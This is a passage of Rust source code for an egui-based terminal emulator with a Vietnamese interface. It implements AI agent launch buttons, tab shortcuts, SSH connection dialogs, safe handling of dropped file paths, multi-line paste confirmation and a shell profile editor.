                                }
                            });
                        });
                    }
                    // Quick launch for AI coding agents: each opens in a new tab, in the current tab's folder.
                    if !agents().is_empty() && self.embedded.is_none() {
                        crate::kit::tb_sep(ui, p);
                        // Not room for every pill beside the tabs at their narrowest (a narrow
                        // window, many agents): one AI chip with a menu, never pills over the tabs.
                        let font = egui::FontId::new(12.0, crate::theme::semibold());
                        let pills: f32 = agents().iter().map(|(_, label, _)| ui.fonts_mut(|f| f.layout_no_wrap(label.to_string(), font.clone(), p.fg).size().x) + 38.0).sum::<f32>() + 24.0;
                        let left = strip_w - ui.min_rect().width();
                        if agents_fit(left, n_tabs, self.popped.len(), pills) {
                            for (cmd, label, rgb) in agents().iter().rev() {
                                if agent_btn(ui, p, label, Color32::from_rgb(rgb[0], rgb[1], rgb[2])).on_hover_text(crate::i18n::tf(format!("Mở {label} ({cmd}) trong tab mới"))).clicked() {
                                    launch = Some((cmd, label));
                                }
                            }
                            ui.label(RichText::new("AI").size(11.0).family(crate::theme::semibold()).color(p.fg2));
                        } else {
                            let ab = chip_btn(ui, p, "ai-agent", crate::i18n::t("Mở AI coding agent trong tab mới"));
                            egui::Popup::menu(&ab).show(|ui| {
                                ui.set_min_width(200.0);
                                for (cmd, label, rgb) in agents() {
                                    let dot = Color32::from_rgb(rgb[0], rgb[1], rgb[2]);
                                    let dot = if p.dark { on_dark(dot) } else { dot };
                                    let (r, b) = ui.allocate_exact_size(egui::vec2(ui.available_width().max(200.0), 28.0), egui::Sense::click());
                                    if b.hovered() {
                                        ui.painter().rect_filled(r, 5.0, p.bg3);
                                    }
                                    crate::icons::paint(ui, egui::Rect::from_center_size(egui::pos2(r.left() + 14.0, r.center().y), egui::vec2(15.0, 15.0)), agent_icon(label), 15.0, dot);
                                    ui.painter().text(egui::pos2(r.left() + 30.0, r.center().y), egui::Align2::LEFT_CENTER, *label, egui::FontId::proportional(13.0), p.fg);
                                    ui.painter().text(egui::pos2(r.right() - 8.0, r.center().y), egui::Align2::RIGHT_CENTER, *cmd, egui::FontId::monospace(11.5), p.fg3);
                                    if b.on_hover_cursor(egui::CursorIcon::PointingHand).clicked() {
                                        launch = Some((cmd, label));
                                        ui.close();
                                    }
                                }
                            });
                        }
                    }
                    self.strip_right_w = ui.min_rect().width();
                });
            });
        });
        if more_find {
            self.find.get_or_insert_with(Find::default).focus = true;
        }
        if let (true, Some(t)) = (more_clear, self.tabs.get_mut(self.active)) {
            clear_tab(ctx, t);
            self.want_focus = true;
        }
        if let (Some(a), Some(t)) = (hist_act, self.tabs.get_mut(self.active)) {
            match a {
                BlockAct::Show(i) => select_block(t, i),
                BlockAct::CopyOut(i) => {
                    let text = block_output(t, i);
                    let n = text.lines().count();
                    ctx.copy_text(text);
                    crate::kit::toast(ctx, crate::kit::Kind::Ok, crate::i18n::tf(format!("Đã sao chép {n} dòng output")));
                }
                BlockAct::Rerun(c, trusted) => rerun(ctx, t, &c, trusted),
                BlockAct::CopyCmd(c) => ctx.copy_text(c),
                BlockAct::Save(c) => self.snips = Some(SnipPalette::with_command(&c)),
            }
            // The snippet form takes the keys itself.
            self.want_focus = self.snips.is_none();
        }
        // A dialog open over the tabs (a paste to confirm, the snippets…): its keys are its own.
        let modal = self.modal_open();
        let close_key = self.embedded.is_none() && ui.input(|i| i.modifiers.ctrl && i.modifiers.shift && i.key_pressed(egui::Key::W));
        if close_key && !modal {
            if let Some(t) = self.tabs.get(self.active) {
                close = Some(vec![t.id]);
            }
        }
        // Ctrl+Tab / Ctrl+Shift+Tab: the next / previous tab (taken before the shell sees a Tab).
        if self.embedded.is_none() && self.tabs.len() > 1 && !modal {
            let (back, fwd) = ui.input_mut(|i| (i.consume_key(egui::Modifiers::CTRL | egui::Modifiers::SHIFT, egui::Key::Tab), i.consume_key(egui::Modifiers::CTRL, egui::Key::Tab)));
            if back || fwd {
                self.active = cycle_tab(self.active, self.tabs.len(), if back { -1 } else { 1 });
                self.want_focus = true;
            }
        }
        // Ctrl+Alt+1…9: that tab, 9 the last one (as in Windows Terminal and browsers).
        if self.embedded.is_none() && !modal && !self.tabs.is_empty() {
            use egui::Key as K;
            for (n, k) in [K::Num1, K::Num2, K::Num3, K::Num4, K::Num5, K::Num6, K::Num7, K::Num8, K::Num9].into_iter().enumerate() {
                if ui.input_mut(|i| i.consume_key(egui::Modifiers::CTRL | egui::Modifiers::ALT, k)) {
                    if let Some(i) = tab_for_digit(n + 1, self.tabs.len()) {
                        self.active = i;
                        self.want_focus = true;
                    }
                }
            }
        }
        let (shift_t, zoom_in, zoom_out, zoom_reset) = ui.input(|i| {
            let cs = i.modifiers.ctrl && i.modifiers.shift;
            let c = i.modifiers.ctrl && !i.modifiers.shift;
            (cs && i.key_pressed(egui::Key::T), c && (i.key_pressed(egui::Key::Equals) || i.key_pressed(egui::Key::Plus)), c && i.key_pressed(egui::Key::Minus), c && i.key_pressed(egui::Key::Num0))
        });
        let (shift_t, zoom_in, zoom_out, zoom_reset) = if self.embedded.is_some() { (false, false, false, false) } else { (shift_t, zoom_in, zoom_out, zoom_reset) };
        if shift_t && !modal {
            new = Some(self.default_profile.clone());
        }
        let step = if zoom_reset { Some(0) } else if zoom_in { Some(1) } else if zoom_out { Some(-1) } else { None };
        if let Some(step) = step {
            let f = font_step(self.font, step);
            if f != self.font {
                self.font = f;
                self.persist(Changed::Font);
            }
        }
        if let Some((i, step)) = moved {
            self.move_tab(i, step);
        }
        if let Some(i) = dup {
            // Same shell, same folder, same colour; the name stays with the original.
            if let Some(t) = self.tabs.get(i) {
                let (prof, dir, color) = (t.profile.clone(), t.cur_dir(), t.color);
                if self.spawn_profile(ctx, prof, dir) {
                    if let Some(n) = self.tabs.last_mut() {
                        n.color = color;
                    }
                }
            }
        }
        if reopen {
            self.reopen_closed(ctx);
        }
        if let Some(ids) = close {
            self.request_close(ids);
        }
        if let Some((id, c)) = recolor {
            if let Some(t) = self.tabs.iter_mut().find(|t| t.id == id) {
                t.color = c;
            }
        }
        if snips_toggle {
            self.toggle_snips();
        }
        if let Some((id, name)) = rename_done {
            self.rename = None;
            if let Some(t) = self.tabs.iter_mut().find(|t| t.id == id) {
                t.name = tab_name(&name);
            }
            self.want_focus = true;
        }
        if let Some(id) = new {
            let cwd = self.tabs.get(self.active).map(|t| t.cur_dir()).unwrap_or_else(Self::home);
            self.new_tab(ctx, &id, cwd);
        }
        if let Some((cmd, label)) = launch {
            self.launch_agent(ctx, cmd, label);
        }
        if self.embedded.is_none() && !modal && ui.input_mut(|i| i.consume_key(egui::Modifiers::ALT | egui::Modifiers::SHIFT, egui::Key::D)) {
            split = Some(Some(true));
        }
        match split {
            Some(Some(side)) => self.split_active(ctx, side),
            Some(None) => self.split = None,
            None => {}
        }
        if let Some((title, args)) = ssh_open {
            self.open_ssh(ctx, title, args);
        }
        if ssh_edit.is_some() {
            self.ssh_form = ssh_edit;
            self.ssh_focus = true;
        }
        if prof_open {
            self.prof_ed = Some(ProfileEditor::default());
        }
        if let Some(d) = open_dir {
            open_in_explorer(ctx, &d);
        }
        if let Some(id) = self.pop_req.take() {
            self.pop_out(id);
        }
        if let Some(key) = focus_pop {
            let vp = popup_vp(key);
            ctx.send_viewport_cmd_to(vp, egui::ViewportCommand::Minimized(false));
            ctx.send_viewport_cmd_to(vp, egui::ViewportCommand::Focus);
        }
        if let Some(i) = dock_pop.and_then(|k| self.popped.iter().position(|q| q.key == k)) {
            let pt = self.popped.remove(i);
            self.dock(pt);
        }
        self.ssh_form_ui(ctx, p);
        self.ssh_del_ui(ctx, p);
        self.profiles_ui(ctx, p);
    }

    /// The confirmation before a saved SSH connection is deleted.
    fn ssh_del_ui(&mut self, ctx: &egui::Context, p: &Palette) {
        let Some(i) = self.ssh_del_ask else { return };
        let Some(h) = ssh_cell().lock().unwrap().get(i).cloned() else {
            self.ssh_del_ask = None;
            return;
        };
        let mut act = 0; // 1 delete, 2 cancel
        let r = egui::Modal::new(egui::Id::NULL.with("term-ssh-del")).frame(egui::Frame::new().fill(p.bg).stroke(egui::Stroke::new(1.0, p.border)).corner_radius(10).inner_margin(18)).show(ctx, |ui| {
            ui.set_width(dialog_width(420.0, ctx.content_rect().width()));
            ui.horizontal(|ui| {
                crate::icons::show(ui, "alert", 16.0, WARN_AMBER);
                ui.label(RichText::new(crate::i18n::t("Xoá kết nối SSH?")).family(crate::theme::semibold()).size(16.0).color(p.fg));
            });
            ui.add_space(4.0);
            ui.add(egui::Label::new(RichText::new(&h.name).family(crate::theme::semibold()).color(p.fg)).truncate());
            ui.add(egui::Label::new(RichText::new(h.args().join(" ")).monospace().size(12.0).color(p.fg2)).truncate());
            ui.add_space(12.0);
            ui.horizontal(|ui| {
                if crate::kit::danger_btn(ui, p, "trash", crate::i18n::t("Xoá")).clicked() {
                    act = 1;
                }
                if crate::kit::btn(ui, p, "", crate::i18n::t("Huỷ")).clicked() {
                    act = 2;
                }
                ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                    ui.label(RichText::new(crate::i18n::t("Esc huỷ")).size(11.5).color(p.fg3));
                });
            });
        });
        if act == 0 && !r.should_close() {
            return;
        }
        self.ssh_del_ask = None;
        self.want_focus = true;
        if act == 1 {
            {
                // Still the one that was shown: Code's panel may have changed the shared list.
                let mut ssh = ssh_cell().lock().unwrap();
                if ssh.get(i).is_some_and(|x| x.name == h.name && x.target == h.target) {
                    ssh.remove(i);
                }
            }
            self.persist(Changed::Ssh);
        }
    }

    /// Add / edit an SSH connection. No password field: ssh asks for it in the terminal.
    fn ssh_form_ui(&mut self, ctx: &egui::Context, p: &Palette) {
        let Some((idx, h)) = self.ssh_form.as_mut() else { return };
        let mut focus = std::mem::take(&mut self.ssh_focus);
        let mut act = 0; // 1 save, 2 save + connect, 3 cancel
        let r = egui::Modal::new(egui::Id::NULL.with("term-ssh-form")).frame(egui::Frame::new().fill(p.bg).stroke(egui::Stroke::new(1.0, p.border)).corner_radius(10).inner_margin(18)).show(ctx, |ui| {
            let w = dialog_width(420.0, ctx.content_rect().width());
            ui.set_width(w);
            let fw = fields_width(ui, w, &["Tên", "Máy", "Cổng", "File khoá"]);
            ui.label(RichText::new(if idx.is_some() { crate::i18n::t("Sửa kết nối SSH") } else { crate::i18n::t("Kết nối SSH mới") }).family(crate::theme::semibold()).size(16.0));
            ui.add_space(8.0);
            egui::Grid::new("ssh-grid").num_columns(2).spacing([10.0, 8.0]).show(ui, |ui| {
                ui.label(crate::i18n::t("Tên"));
                let nr = ui.add(egui::TextEdit::singleline(&mut h.name).hint_text("staging-web").desired_width(fw).min_size(egui::vec2(0.0, 30.0)).align(egui::Align2::LEFT_CENTER));
                if std::mem::take(&mut focus) {
                    nr.request_focus();
                }
                ui.end_row();
                ui.label(crate::i18n::t("Máy"));
                ui.add(egui::TextEdit::singleline(&mut h.target).hint_text("user@10.0.0.5").desired_width(fw).min_size(egui::vec2(0.0, 30.0)).align(egui::Align2::LEFT_CENTER));
                ui.end_row();
                ui.label(crate::i18n::t("Cổng"));
                ui.scope(|ui| {
                    // The fill of the fields around it, not a button's grey.
                    let fill = ui.visuals().text_edit_bg_color();
                    ui.visuals_mut().widgets.inactive.weak_bg_fill = fill;
                    ui.visuals_mut().widgets.hovered.weak_bg_fill = fill;
                    ui.add_sized([72.0, 30.0], egui::DragValue::new(&mut h.port).range(1..=65535));
                });
                ui.end_row();
                ui.label(crate::i18n::t("File khoá"));
                if pick_row(ui, p, fw, &mut h.key, crate::i18n::t("tuỳ chọn, vd. ~/.ssh/id_ed25519"), false) {
                    let start = dirs::home_dir().map(|d| d.join(".ssh")).unwrap_or_default();
                    if let Some(f) = rfd::FileDialog::new().set_directory(start).pick_file() {
                        h.key = f.to_string_lossy().into_owned();
                    }
                }
                ui.end_row();
            });
            ui.add_space(6.0);
            ui.label(RichText::new(crate::i18n::t("Mật khẩu (nếu có) bạn gõ trong terminal khi ssh hỏi — DevSuite không lưu mật khẩu.")).size(12.0).color(p.fg3));
            let problem = ssh_target_problem(&h.target);
            if let Some(why) = problem {
                ui.add_space(4.0);
                ui.label(RichText::new(crate::i18n::t(why)).size(12.0).color(crate::kit::bad_text(p)));
            }
            ui.add_space(10.0);
            let ok = !h.target.trim().is_empty() && problem.is_none();
            let why = crate::i18n::t(problem.unwrap_or("Nhập máy (vd. user@10.0.0.5) trước"));
            ui.horizontal(|ui| {
                ui.add_enabled_ui(ok, |ui| {
                    if crate::kit::primary_btn(ui, p, "", crate::i18n::t("Lưu & kết nối")).on_disabled_hover_text(why).clicked() {
                        act = 2;
                    }
                    if crate::kit::btn(ui, p, "", crate::i18n::t("Lưu")).on_disabled_hover_text(why).clicked() {
                        act = 1;
                    }
                });
                if crate::kit::btn(ui, p, "", crate::i18n::t("Huỷ")).clicked() {
                    act = 3;
                }
            });
            // Enter in any field saves and connects, as the main button does.
            if ok && act == 0 && ui.input(|i| i.key_pressed(egui::Key::Enter) && i.modifiers.is_none()) {
                act = 2;
            }
        });
        if r.should_close() && act == 0 {
            act = 3;
        }
        if act == 0 {
            return;
        }
        let (idx, mut h) = self.ssh_form.take().unwrap();
        self.want_focus = true;
        if act == 3 {
            return;
        }
        if h.name.trim().is_empty() {
            h.name = h.target.trim().to_string();
        }
        {
            let mut ssh = ssh_cell().lock().unwrap();
            match idx {
                Some(i) if i < ssh.len() => ssh[i] = h.clone(),
                _ => ssh.push(h.clone()),
            }
        }
        self.persist(Changed::Ssh);
        if act == 2 {
            self.open_ssh(ctx, h.name.clone(), h.args());
        }
    }

    /// Runs an agent CLI in a new tab through PowerShell, which stays open when the agent exits.
    fn launch_agent(&mut self, ctx: &egui::Context, cmd: &str, label: &str) {
        let cwd = self.tabs.get(self.active).map(|t| t.cur_dir()).unwrap_or_else(Self::home);
        let shell = self.profiles.iter().find(|p| p.key == "pwsh").map(|p| p.exe.clone()).unwrap_or_else(|| system32(r"WindowsPowerShell\v1.0\powershell.exe"));
        let p = Profile { id: "agent", key: "agent".into(), name: label.to_string(), exe: shell, args: vec!["-NoLogo".into(), "-NoExit".into(), "-Command".into(), cmd.to_string()], dir: None, env: vec![] };
        self.spawn_profile(ctx, p, cwd);
    }

    /// The profile with key `key`, else the first one.
    fn profile_by_key(&self, key: &str) -> Option<Profile> {
        let list = self.profile_list();
        list.iter().find(|p| p.key == key).or(list.first()).cloned()
    }

    /// Files dragged onto the Terminal tab: a folder opens a new tab there, a file's path is typed
    /// at the prompt, quoted for the shell (never run: no Enter).
    fn drops(&mut self, ui: &egui::Ui, p: &Palette, ctx: &egui::Context) {
        if self.embedded.is_some() || self.modal_open() {
            return;
        }
        let (hover, dropped) = ctx.input(|i| (!i.raw.hovered_files.is_empty(), i.raw.dropped_files.iter().map(|f| f.path().to_path_buf()).collect::<Vec<_>>()));
        if hover {
            let area = ui.available_rect_before_wrap().shrink(8.0);
            let painter = ctx.layer_painter(egui::LayerId::new(egui::Order::Foreground, egui::Id::NULL.with("term-drop")));
            painter.rect(area, 10.0, crate::kit::mix(p.bg, p.accent, 0.08).gamma_multiply(0.94), egui::Stroke::new(2.0, p.accent), egui::StrokeKind::Inside);
            let ic = egui::Rect::from_center_size(area.center() - egui::vec2(0.0, 26.0), egui::vec2(30.0, 30.0));
            painter.text(ic.center(), egui::Align2::CENTER_CENTER, "⤓", egui::FontId::proportional(28.0), p.accent);
            painter.text(area.center() + egui::vec2(0.0, 6.0), egui::Align2::CENTER_CENTER, crate::i18n::t("Thả thư mục để mở terminal tại đó"), egui::FontId::new(15.0, crate::theme::semibold()), p.fg);
            painter.text(area.center() + egui::vec2(0.0, 28.0), egui::Align2::CENTER_CENTER, crate::i18n::t("Thả file để dán đường dẫn vào dấu nhắc (không tự chạy)"), egui::FontId::proportional(12.5), p.fg2);
        }
        if dropped.is_empty() {
            return;
        }
        let (dirs, files) = split_drops(&dropped);
        if !dirs.is_empty() {
            let Some(pr) = self.profile_by_key(&self.default_profile.clone()) else { return };
            for d in dirs.into_iter().take(6) {
                self.spawn_profile(ctx, pr.clone(), d);
            }
            return;
        }
        let Some(t) = self.tabs.get_mut(self.active) else { return };
        if files.is_empty() || t.done.load(Ordering::SeqCst) {
            return;
        }
        let kind = drop_kind(&t.profile);
        if files.iter().any(|f| unsafe_to_type(f, kind)) {
            ctx.copy_text(files.iter().map(|f| f.to_string_lossy()).collect::<Vec<_>>().join("\n"));
            crate::kit::toast(ctx, crate::kit::Kind::Info, crate::i18n::t("Tên file có $ hoặc dấu `, shell này có thể hiểu là lệnh: đã sao chép đường dẫn thay vì dán vào dấu nhắc."));
            return;
        }
        // A file name may hold a line break of Unicode's (U+2028), which a paste sends as Enter.
        let text = snippet_paste_text(&files.iter().map(|f| quote_path(f, kind)).collect::<Vec<_>>().join(" "));
        scroll_to_bottom(t);
        t.paste(&text);
        self.want_focus = true;
        crate::kit::toast(ctx, crate::kit::Kind::Ok, crate::i18n::t("Đã dán đường dẫn — không tự chạy"));
    }

    /// The confirmation of a multi-line paste: its lines, then paste as is, as one line, or not.
    fn paste_ui(&mut self, ctx: &egui::Context, p: &Palette) {
        let Some(ask) = self.paste_ask.as_mut() else { return };
        let (lines, ends) = paste_preview(&ask.text);
        let mut act = 0; // 1 paste, 2 one line, 3 cancel
        let r = egui::Modal::new(egui::Id::NULL.with("term-paste-ask")).frame(egui::Frame::new().fill(p.bg).stroke(egui::Stroke::new(1.0, p.border)).corner_radius(10).inner_margin(18)).show(ctx, |ui| {
            ui.set_width(dialog_width(540.0, ctx.content_rect().width()));
            ui.horizontal(|ui| {
                crate::icons::show(ui, "alert", 16.0, WARN_AMBER);
                ui.label(RichText::new(crate::i18n::tf(format!("Dán {} dòng?", lines.len()))).family(crate::theme::semibold()).size(16.0).color(p.fg));
            });
            ui.label(RichText::new(crate::i18n::t("Mỗi dòng có thể chạy như một lệnh riêng khi dán vào shell. Xem lại trước khi dán.")).size(12.0).color(p.fg3));
            if ends {
                ui.label(RichText::new(crate::i18n::t("Đoạn dán kết thúc bằng xuống dòng — dòng cuối sẽ chạy ngay.")).size(12.0).color(crate::kit::warn_text(p)));
            }
            if ask.mirror.is_some() {
                ui.label(RichText::new(crate::i18n::t("Đang gửi phím tới cả hai khung: cả hai shell sẽ nhận đoạn dán.")).size(12.0).color(crate::kit::warn_text(p)));
            }
            ui.add_space(8.0);
            egui::Frame::new().fill(p.bg2).stroke(egui::Stroke::new(1.0, p.border)).corner_radius(6).inner_margin(8).show(ui, |ui| {
                ui.set_width(ui.available_width());
                egui::ScrollArea::both().max_height(220.0).auto_shrink([false, true]).show(ui, |ui| {
                    // Lines of code, not rows of controls.
                    ui.spacing_mut().interact_size.y = 18.0;
                    ui.spacing_mut().item_spacing.y = 1.0;
                    for (i, l) in lines.iter().enumerate().take(500) {
                        ui.horizontal(|ui| {
                            ui.label(RichText::new(format!("{:>3}", i + 1)).monospace().size(11.5).color(p.fg3));
                            ui.add(egui::Label::new(RichText::new(l).monospace().size(12.0).color(p.fg)).extend());
                        });
                    }
                    if lines.len() > 500 {
                        ui.label(RichText::new(crate::i18n::tf(format!("… và {} dòng nữa", lines.len() - 500))).size(12.0).color(p.fg3));
                    }
                });
            });
            ui.add_space(8.0);
            ui.checkbox(&mut ask.dont_ask, crate::i18n::t("Không hỏi lại (bật lại trong menu Chọn shell)"));
            ui.add_space(10.0);
            ui.horizontal(|ui| {
                if ui.add(crate::kit::primary(crate::i18n::t("Dán"), p).min_size(egui::vec2(72.0, 30.0))).clicked() || ui.input(|i| i.key_pressed(egui::Key::Enter)) {
                    act = 1;
                }
                if crate::kit::btn(ui, p, "", crate::i18n::t("Dán thành một dòng")).on_hover_text(crate::i18n::t("Thay xuống dòng bằng dấu cách — không lệnh nào tự chạy")).clicked() {
                    act = 2;
                }
                if crate::kit::btn(ui, p, "", crate::i18n::t("Huỷ")).clicked() {
                    act = 3;
                }
                ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                    // A narrow window: the keys hint gives way to the buttons.
                    ui.add(egui::Label::new(RichText::new(crate::i18n::t("Enter dán · Esc huỷ")).size(11.5).color(p.fg3)).truncate());
                });
            });
        });
        if r.should_close() && act == 0 {
            act = 3;
        }
        if act == 0 {
            return;
        }
        let Some(ask) = self.paste_ask.take() else { return };
        self.want_focus = true;
        if act == 3 {
            return;
        }
        if ask.dont_ask {
            self.paste_warn = false;
            self.persist(Changed::PasteWarn);
        }
        let text = if act == 2 { snippet_paste_text(&ask.text) } else { ask.text };
        for id in [Some(ask.tab), ask.mirror].into_iter().flatten() {
            if let Some(t) = self.tabs.iter_mut().find(|t| t.id == id).filter(|t| !t.done.load(Ordering::SeqCst)) {
                scroll_to_bottom(t);
                t.paste(&text);
            }
        }
    }

    /// The profile editor: the built-in shells and the user's own (program, arguments, start
    /// folder, environment), which one new tabs use.
    fn profiles_ui(&mut self, ctx: &egui::Context, p: &Palette) {
        if self.prof_ed.is_none() {
            return;
        }
        let builtins = self.profiles.clone();
        let custom = custom_cell().lock().unwrap().clone();
        let default = self.default_profile.clone();
        let Some(ed) = self.prof_ed.as_mut() else { return };
        let (mut close, mut save, mut delete, mut make_default, mut open) = (false, None::<(Option<usize>, CustomProfile, bool)>, None::<usize>, None::<String>, None::<String>);
        let mut cancel_form = false;
        let r = egui::Modal::new(egui::Id::NULL.with("term-profiles")).frame(egui::Frame::new().fill(p.bg).stroke(egui::Stroke::new(1.0, p.border)).corner_radius(10).inner_margin(18)).show(ctx, |ui| {
            let w = dialog_width(580.0, ctx.content_rect().width());
            ui.set_width(w);
            let fw = fields_width(ui, w, &["Tên", "Chương trình", "Tham số", "Thư mục bắt đầu", "Biến môi trường"]);
            ui.horizontal(|ui| {
                crate::icons::show(ui, "terminal", 16.0, p.accent);
                let title = match &ed.form {
                    None => crate::i18n::t("Hồ sơ shell"),
                    Some((None, ..)) => crate::i18n::t("Thêm hồ sơ"),
                    Some(_) => crate::i18n::t("Sửa hồ sơ"),
                };
                ui.label(RichText::new(title).family(crate::theme::semibold()).size(16.0).color(p.fg));
            });
            ui.label(RichText::new(crate::i18n::t("Mỗi hồ sơ là một loại tab: chương trình, tham số, thư mục bắt đầu và biến môi trường.")).size(12.0).color(p.fg3));
            ui.add_space(10.0);
            if let Some((idx, c, def)) = ed.form.as_mut() {
                let field = |ui: &mut egui::Ui, text: &mut String, hint: &str, w: f32, mono: bool| {
                    let mut e = egui::TextEdit::singleline(text).hint_text(hint).desired_width(w).min_size(egui::vec2(0.0, 30.0)).align(egui::Align2::LEFT_CENTER);
                    if mono {
                        e = e.font(egui::TextStyle::Monospace);
                    }
                    ui.add(e)
                };
                egui::Grid::new("term-prof-form").num_columns(2).spacing([10.0, 8.0]).show(ui, |ui| {
                    ui.label(crate::i18n::t("Tên"));
                    let nr = field(ui, &mut c.name, crate::i18n::t("vd. Nushell, PowerShell không profile"), fw, false);
                    if std::mem::take(&mut ed.focus) {
                        nr.request_focus();
                    }
                    ui.end_row();
                    ui.label(crate::i18n::t("Chương trình"));
                    if pick_row(ui, p, fw, &mut c.exe, r"C:\Program Files\PowerShell\7\pwsh.exe", true) {
                        if let Some(f) = rfd::FileDialog::new().add_filter(crate::i18n::t("Chương trình"), &["exe", "cmd", "bat"]).pick_file() {
                            c.exe = f.to_string_lossy().into_owned();
                        }
                    }
                    ui.end_row();
                    ui.label(crate::i18n::t("Tham số"));
                    field(ui, &mut c.args, "-NoLogo -NoProfile", fw, true);
                    ui.end_row();
                    ui.label(crate::i18n::t("Thư mục bắt đầu"));
                    if pick_row(ui, p, fw, &mut c.dir, crate::i18n::t("để trống: thư mục của tab đang mở"), false) {
                        if let Some(d) = rfd::FileDialog::new().pick_folder() {
                            c.dir = d.to_string_lossy().into_owned();
                        }
                    }
                    ui.end_row();
                    ui.label(crate::i18n::t("Biến môi trường"));
                    ui.add(egui::TextEdit::multiline(&mut c.env).font(egui::TextStyle::Monospace).hint_text("NODE_ENV=development\nRUST_LOG=debug").desired_rows(3).desired_width(fw).margin(egui::Margin::symmetric(10, 6)));
                    ui.end_row();
                });
                ui.add_space(6.0);
                ui.checkbox(def, crate::i18n::t("Dùng làm mặc định cho tab mới"));
                let note = match custom_kind(&c.exe) {
                    "custom" if !c.exe.trim().is_empty() => crate::i18n::t("Shell này chạy không có tích hợp: không đánh dấu từng lệnh, không theo dõi thư mục."),
                    "custom" => "",
                    _ => crate::i18n::t("Có tích hợp shell: đánh dấu từng lệnh, mã thoát, thư mục hiện tại."),
                };
                if !note.is_empty() {
                    ui.label(RichText::new(note).size(12.0).color(p.fg3));
                }
                let dir = c.dir.trim();
                if !dir.is_empty() && !is_remote(dir) && !Path::new(dir).is_dir() {
                    ui.label(RichText::new(crate::i18n::t("Thư mục không tồn tại — tab sẽ mở ở thư mục hiện tại.")).size(12.0).color(crate::kit::warn_text(p)));
                }
                let problem = c.problem();
                if let Some(e) = &problem {
                    ui.label(RichText::new(e.as_str()).size(12.0).color(crate::kit::bad_text(p)));
                }
                ui.add_space(10.0);
                ui.horizontal(|ui| {
                    if ui.add_enabled(problem.is_none(), crate::kit::primary(crate::i18n::t("Lưu"), p).min_size(egui::vec2(72.0, 30.0))).clicked() {
                        save = Some((*idx, c.clone(), *def));
                    }
                    if crate::kit::btn(ui, p, "", crate::i18n::t("Huỷ")).clicked() {
                        cancel_form = true;
                    }
                });
                return;
            }
            egui::ScrollArea::vertical().max_height(360.0).auto_shrink([false, true]).show(ui, |ui| {
                let rows = builtins.iter().map(|b| (None, b.key.clone(), b.name.clone(), format!("{} {}", b.exe, b.args.join(" ")))).chain(custom.iter().enumerate().map(|(i, c)| (Some(i), c.key.clone(), c.name.clone(), format!("{} {}", c.exe, c.args))));
                for (ci, key, name, line) in rows {
                    if let Some(i) = ci.filter(|i| ed.confirm_del == Some(*i)) {
                        ui.horizontal(|ui| {
                            ui.set_min_height(38.0);
                            ui.label(RichText::new(crate::i18n::tf(format!("Xoá hồ sơ «{name}»?"))).color(p.fg));
                            ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                                if crate::kit::btn(ui, p, "", crate::i18n::t("Huỷ")).clicked() {
                                    ed.confirm_del = None;
                                }
                                if crate::kit::danger_btn(ui, p, "trash", crate::i18n::t("Xoá")).clicked() {
                                    delete = Some(i);
                                }
                            });
                        });
                        continue;
                    }
                    let (rect, resp) = ui.allocate_exact_size(egui::vec2(ui.available_width(), 42.0), egui::Sense::hover());
                    if resp.hovered() {
                        ui.painter().rect_filled(rect, 6.0, p.bg2);
                    }
                    let is_def = key == default;
                    let tw = rect.width() - 230.0;
                    let title = crate::kit::elide(ui, &name, tw, 13.5);
                    ui.painter().text(egui::pos2(rect.left() + 10.0, rect.top() + 12.0), egui::Align2::LEFT_CENTER, title, egui::FontId::new(13.0, crate::theme::semibold()), p.fg);
                    let mono = egui::FontId::monospace(11.0);
                    // Cut in the middle: the end of the path says which program it is.
                    let sub = crate::kit::elide_middle_with(line.trim(), tw, |x| ui.fonts_mut(|g| g.layout_no_wrap(x.to_string(), mono.clone(), p.fg).size().x));
                    ui.painter().text(egui::pos2(rect.left() + 10.0, rect.top() + 29.0), egui::Align2::LEFT_CENTER, sub, mono, p.fg3);
                    let mut child = ui.new_child(egui::UiBuilder::new().max_rect(egui::Rect::from_min_max(egui::pos2(rect.right() - 224.0, rect.top() + 6.0), rect.max - egui::vec2(4.0, 6.0))).layout(egui::Layout::right_to_left(egui::Align::Center)));
                    child.spacing_mut().item_spacing.x = 4.0;
                    if let Some(i) = ci {
                        if crate::kit::icon_btn(&mut child, p, "trash", crate::i18n::t("Xoá")).clicked() {
                            ed.confirm_del = Some(i);
                        }
                        if crate::kit::icon_btn(&mut child, p, "edit", crate::i18n::t("Sửa")).clicked() {
                            ed.form = Some((Some(i), custom[i].clone(), is_def));
                            ed.focus = true;
                        }
                    } else {
                        // The built-in shells have neither: the other buttons still line up.
                        child.add_space(2.0 * 28.0);
                    }
                    if crate::kit::icon_btn(&mut child, p, "play", crate::i18n::t("Mở tab mới với hồ sơ này")).clicked() {
                        open = Some(key.clone());
                    }
                    if is_def {
                        child.label(RichText::new(crate::i18n::t("✓ Mặc định")).size(12.0).family(crate::theme::semibold()).color(p.accent));
                    } else if crate::kit::btn(&mut child, p, "", crate::i18n::t("Đặt mặc định")).clicked() {
                        make_default = Some(key.clone());
                    }
                }
                if custom.is_empty() {
                    ui.add_space(6.0);
                    ui.label(RichText::new(crate::i18n::t("Chưa có hồ sơ riêng. Thêm một hồ sơ để chạy shell khác (Nushell, PowerShell không profile…) hoặc đặt sẵn biến môi trường.")).size(12.0).color(p.fg3));
                }
            });
            ui.add_space(10.0);
            ui.horizontal(|ui| {
                if crate::kit::btn(ui, p, "plus", crate::i18n::t("Thêm hồ sơ")).clicked() {
                    ed.form = Some((None, CustomProfile::default(), false));
                    ed.focus = true;
                }
                ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                    if crate::kit::btn(ui, p, "", crate::i18n::t("Đóng")).clicked() {
                        close = true;
                    }
                });
            });
        });
        let in_form = self.prof_ed.as_ref().is_some_and(|e| e.form.is_some());
        if r.should_close() {
            if in_form {
                cancel_form = true;
            } else {
                close = true;
            }
        }
        if cancel_form {
            if let Some(e) = self.prof_ed.as_mut() {
                e.form = None;
            }
        }
        if let Some((idx, mut c, def)) = save {
            c.name = c.name.trim().to_string();
            c.exe = c.exe.trim().to_string();
            let key = {
                let mut l = custom_cell().lock().unwrap();
                match idx {
                    Some(i) if i < l.len() => {
                        c.key = l[i].key.clone();
                        l[i] = c.clone();
                    }
                    _ => {
                        c.key = new_custom_key(&l);
                        l.push(c.clone());
                    }
                }
                c.key
            };
            self.persist(Changed::Custom);
            if def {
                make_default = Some(key);
            } else if self.default_profile == key {
                // No longer the default: back to the first built-in shell.
